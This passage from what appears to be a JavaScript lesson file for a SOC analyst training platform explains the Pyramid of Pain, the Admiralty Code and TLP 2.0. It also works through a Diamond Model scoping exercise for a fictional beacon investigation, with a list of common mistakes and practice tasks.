        { h: 'The Pyramid of Pain: what blocking costs', md: `Six levels, bottom to top: **hash values** (trivial to beat — recompile defeats them), **IP addresses** (easy — cheap VPS and residential proxies), **domain names** (simple — new registration leaves traces but costs minutes), **network/host artifacts** (annoying — the attacker must actually change the tool's behavior), **tools** (challenging — switching toolchains loses their operational muscle memory), **TTPs** (tough — changing them means retraining the whole operation). The trap: a SOC consuming vendor IOC feeds spends its day on levels 1-3, where the attacker's cost is pocket change and the pain resets every rotation. The value: levels 4-6 survive every infrastructure rotation, which is why durable detections encode artifacts and behavior chains, not hashes.` },
        { h: 'Climbing the pyramid in practice', md: `Escalate every indicator upward as a habit. A hash hit answers "*where else did THIS file run*" — always run that fleet-wide hunt, then extract the **artifacts** that survive recompilation: the URI path, the mutex, the User-Agent + JA3 combination, the registry-key pattern. A domain block should always end in the DNS **retrohunt** — "*who asked for this before the alert*" — which converts a bottom-level block into scoping evidence. When you hand findings to L3, hand artifacts and behavior, not just IOCs: a detection on "beaconing with fixed URI and non-browser fingerprint" outlives every C2 IP the family will ever rent. This is why the platform stamps ATT&CK technique IDs on every alert — techniques are pyramid level 6.` },
        { h: 'Rating and sharing what you learned', md: `Two standards govern the intelligence you consume and produce. The **Admiralty Code** rates every claim as reliability × credibility: source reliability A (completely reliable) through F (cannot be judged), information credibility 1 (confirmed) through 6 (cannot be judged) — written inline as "B2: usually-reliable vendor feed, probably true". Rate *claims*, not vendors: an A-rated feed still carries 5-rated garbage on any specific claim. **TLP 2.0** controls where information may travel: RED (named recipients only), AMBER+STRICT (your org only), AMBER (org + partners on need-to-know), GREEN (community), CLEAR (public). The marking travels with the information — quoting an AMBER detail in a GREEN report is an AMBER disclosure, and inheriting the stricter marking when unsure is the reflex that keeps you employed.` },
      ],
      tips: [
        'Run the three pivot questions on every C2 case: who else touched this infrastructure, what else ran on this victim, what does this capability say about the adversary.',
        'Say the pain level out loud when you block something: "hash — level 1, the attacker retools tonight" — then run the retrohunt that makes the block worth doing.',
      ],
      worked: {
        scenario: 'You confirmed a beacon from WS-FIELD-118 to 203.0.113.44 over HTTPS (proxy log, 60-second jitter), an EDR hit on loader hash 9f3c...ab21 with a scheduled-task persistence event, and a staging archive on an internal share. Your lead asks for scope before the bridge call in 20 minutes.',
        steps: [
          { action: 'Fill the diamond for the confirmed event first', detail: 'Adversary: unknown, inferred commodity (opportunistic). Capability: signed loader + beacon, T1053.005 persistence. Infrastructure: C2 IP 203.0.113.44, self-signed cert, bulletproof hosting ASN. Victim: WS-FIELD-118, field-services user with local admin. Two vertices are evidence-rich, infrastructure is partial, adversary is inference — that is the honest starting map.' },
          { action: 'Walk the infrastructure→victim pivot for scope', detail: 'Proxy and DNS retrohunt over ±7 days for 203.0.113.44, the cert fingerprint and the domain: one additional host touched the same IP during the same window — WS-LOG-02, a logs collector. Scope becomes two hosts, not one, and the bridge call gets the answer that matters before anyone asks "is it just that laptop?".' },
          { action: 'Walk the capability→victim pivot to explain the second host', detail: 'Fleet-wide EDR hunt on the loader hash: zero hits elsewhere — but a hunt on the loader\'s imphash (which survives recompilation, pyramid level 4 thinking) surfaces the same family signature on WS-LOG-02 two days earlier. The hash said "no spread"; the imphash said "same tool, different sample". Scoping on level-1 indicators alone would have missed it.' },
          { action: 'Walk the victim→capability pivot on patient zero', detail: 'Unexplained executions on WS-FIELD-118 in the window: a portable archive utility run minutes after the first beacon. Now the collection stage has a face, and the staging archive has a probable creator — the incident timeline gains an ordered story instead of isolated alerts.' },
          { action: 'Classify and hand upward', detail: 'Stages: Delivery via valid VPN credentials (suspected — breach-dump match), Installation supported (task event), C2 supported, Collection suspected (staged archive), Exfiltration not observed (no egress evidence). Hand L3 the surviving artifacts: imphash, URI pattern, JARM — pyramid levels 4-6 — and mark the intel package TLP:AMBER with Admiralty B2 for the vendor claims used.' },
        ],
        verdict: 'Scope went from one host to two through infrastructure→victim pivoting, and from hash-miss to family-match through imphash hunting — the difference between level-1 and level-4 indicators in one investigation. The diamond chain shows its real value in the handoff: stages classified honestly (two suspected, one not observed), artifacts packaged for durable detections, and the adversary vertex left as labeled inference rather than invented attribution.',
      },
      mistakes: [
        'Scoping only on the triggering hash. Hashes are level-1 indicators — recompilation defeats them, and "no other hits" on the hash alone is not a scope statement. Hunt imphash, JA3 and artifacts before declaring the blast radius.',
        'Filling the Adversary vertex from a single data point. Attribution needs converging patterns (infrastructure overlap, capability reuse, operational tempo) — one shared feature is a lead, not an attribution.',
        'Treating "not observed" exfiltration as "no exfiltration". A staged archive with no captured egress is a suspected-exfil case with a telemetry gap to state, not an all-clear.',
        'Quoting partner intel in your own report without checking its TLP marking. The marking travels with the information, and inheriting the stricter level is always the safe reflex.',
      ],
      practice: {
        guided: 'Take the confirmed WS-FIELD-118 beacon and write the four Diamond vertices as they stand from the evidence given (no guessing). Mark each vertex: evidence-rich, partial, or inference. Then write the two pivot questions you would run first and why those two come before any others.',
        challenge: 'The imphash hunt surfaces the family on a third host — a domain controller\'s backup proxy. Rewrite the bridge update in four sentences: new scope, what classification each stage now carries, what you recommend containing immediately, and what stays suspected with a stated reason.',
      },
      takeaway: 'The Diamond Model turns scoping into a checklist of pivots — infrastructure→victim for blast radius, capability→victim for host explanation, capability→adversary for sanity-checked attribution — and the Pyramid of Pain tells you which indicators earn durable detections and which merely buy a quiet night. Run both on every escalated case: fill the four vertices honestly, walk the pivots until they stop producing hosts, and hand artifacts and techniques upward instead of hashes.',
      killChain: ['Command and Control'],
    },

  ], L2X_EXPANSION),
}
